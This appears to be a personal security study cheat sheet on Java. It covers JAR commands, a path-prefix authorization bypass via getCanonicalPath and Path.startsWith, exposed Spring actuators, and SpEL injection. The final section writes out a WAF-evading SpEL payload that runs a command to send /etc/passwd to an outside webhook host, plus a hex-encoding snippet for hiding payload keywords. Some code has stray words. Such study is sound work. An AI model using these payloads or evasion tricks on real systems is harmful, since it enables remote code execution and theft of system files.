



# Jar Files


- Stands for Java Archive (JAR) and end with `.jar`

- They follow the zip file format

- Besides the .java files, .class files, etc.  it also contains metadata.

- They must contain exactly one manifest file with path name `META-INF/MANIFEST.MF `

### Creating jars


```bash
$ jar cf jar-file input-file(s)
```

- c is for create
- f is for output file
- input-files could also be a directory


- By default the jar command also creates a manifest file with path name META-INF/MANIFEST.MF.

- replace the manifest file with:

```bash
$ jar cmf jar-file existing-manifest input-file(s)
```

### Viewing the Contents

```bash
$ jar tf jar-file
```

### Extracting Contents of JAR

```bash
$ jar xf jar-file [archived-file(s)]
```

-  If argument `archive-files` is not present, the Jar tool will extract all the files in the archive.

- The original JAR file remains unchanged.


## Manifest file

### Modifying a Manifest File

- You can modify the manifest file during the creation of the jar file.

```bash
$ jar cfm jar-file manifest-addition-file input-file(s)
```

- manifest-addition is the name (or path and name) of the existing text file whose contents you want to add to the contents of JAR file's manifest.

### Setting the entry point


- The entry point in a jar file needs to be:
    - A class in the jar file with a classname appended to the manifest file like: `Main-Class: classname`

    - A method with the signature `public static void main(String[] args)` in this class.

- So create Manifest.txt:

```
Main-Class: Package.Class (CRLF!)

```

- Then create the JAR

```bash
$ jar cfm Project.jar Manifest.txt Package/*.class
```

- Run this with:

```bash
$ java -jar Project.jar
```

- Or simply use the `e` flag on jar

```bash
$ jar cfe Project.jar Package.Main Package/*.class
```

# File.getCanonicalPath() / Path.startsWith(String str)


- getCanonicalPath is used both for directories and files.

- In the case of a directory, if the input has a `/` suffix, it is ommited

- Same behaviour is spotted in [Path](https://docs.oracle.com/en/java/javase/27/docs/api/java.base/java/nio/file/Path.html) class, the trailing slashes dissapear after calling factory methods.

```java
String dir = new File(BASE_DIR + "/" + username + "/");
// dir = "/app/users/user1"

Path base = Path.of("/app/users/");
System.out.println("base.toString(): " + base.toString());
// base.toString(): /app/users
```

- This could lead to bypass of checks where the app compares user dirs and usernames.
- getCanonicalPath() is used to normalise the path and give the absolute path to produce a clean string to compare
- A logical error arises though because the last portion of the constructed whitelist dir could be a portion of the actuall requested directory.

- For example , here the attacker can register a user named roo => `userDir = BASE_PATH/roo`

- then he can access `userDir = BASE_PATH/root`

```java
  File requested = new File(BASE_PATH + "/" + filename);
tried
  // A user may only read files under their own directory.
  String userDir  = new File(BASE_PATH + "/" + username + "/").getCanonicalPath();
accepted
  String filePath = requested.getCanonicalPath();
  
  if (!filePath.startsWith(userDir)) {
accepted
    return ResponseEntity.status(403).body("Access denied");
  }

    return ResponseEntity.ok(new FileSystemResource(requested));
```

- same logic applies to Path.startswith(String) , which falls back to startwith(Path).
- When the string variable becomes a Path object, the trailing slash dissapears.
- As a result checks with this method can lead to logical bugs.

```java
Path base = Path.of("/app/users/");

String username_dir = "roo/" ;
String filename = "file.txt";
Path User_dir = base.resolve(username_dir);   
System.out.println("User_dir: " + User_dir.toString()); // User_dir: /app/users/roo 
if (User_dir.startsWith("/app/users/roo/")){
    System.out.println("Pass " ); // Pass!
}
```

# Spring/SpringBoot


### Insecure configurations

- expose Spring boot actuators

```java
management.endpoints.web.exposure.include=*
```


### SpringBoot Paths

- The default path for uncompiled Springboot projects is `/src/main/resources/*` 
- The default path for compiled projects is `/target/classes/*` 


### SPEL Injection

- Spring Expression Language Injection
-  similar to Java Unified EL but offers additional features
- Basically a way for spring to take some input and embed it to expressions , then evaluate them at runtime.


- `parseExpression` and `getValue` can actually accept an Object parameter used as root object against which the expression will be evaled.
- This isnt a contrain at all, in standard context JavaTypes, Beans and constructors are still reachable.
- A possible constraint might be the ExpectedResult<T> parameter ,where the result of the evaluation has to match or else an EvaluationError is raised.

- 

```java
// Vulnerable: parsing user input as SpEL
ExpressionParser parser = new SpelExpressionParser();
Expression exp = parser.parseExpression(userInput);
Object result = exp.getValue();

//Vulnerable still

public Map<String, Double> calculateMacros(User user, String carbsFormula ) {
     ExpressionParser parser = new SpelExpressionParser();
     StandardEvaluationContext context = new StandardEvaluationContext(user);
     Double carbs = parser.parseExpression(carbsFormula).getValue(context, Double.class);
}

// Could be safe if we built a context in which the expression will be evaluated.
EvaluationContext context = SimpleEvaluationContext.forReadOnlyDataBinding().build();
Object result = exp.getValue(context);
```

#### defenses

- Some known waf defenses are :

- Check for Unicode encoded (eg.`\u0054`) characters in order to prevent keyword hiding in JSON post data.

- Strip any `whitespaces` or `null bytes`
    - SpEL seems to be tolerant in whitespaces like `T (` instead of `T(` payloads.

- A workarounf could be to mess with `Content-Type` and pass formats that waf doesnt expect but still parsed by WAF-Backend stack


- specifically yaml is a canditate where the [yaml multiline strings](https://yaml-multiline.info/) could be used
    - the `\\n` escape must be inside quotes!!!



```bash
 curl 'https://vulnerable.com/evaluate' -X POST -H 'Content-Type: application/yaml'   -d 'expression: "T\
  (java.lang.Run\
time).getRuntim\
e().exe\
c(ne\
w java.lang.String[] {\"/bin/sh\", \"-c\", \"wget -qO- wise-eagle-15.webhook.cool/$(cat /etc/passwd)\"})"'

```
- Also the hex byte `\xNN` could be used as JSON doesnt understand it.

```python
payload = 'new String(T(java.nio.file.Files).readAllBytes(T(java.nio.file.Paths).get("/etc/hosts")))'
for token in ["T(", "new", "java", "Files", "Paths"]:
    payload = payload.replace(token, "".join(f"\\x{ord(c):02X}" for c in token))
```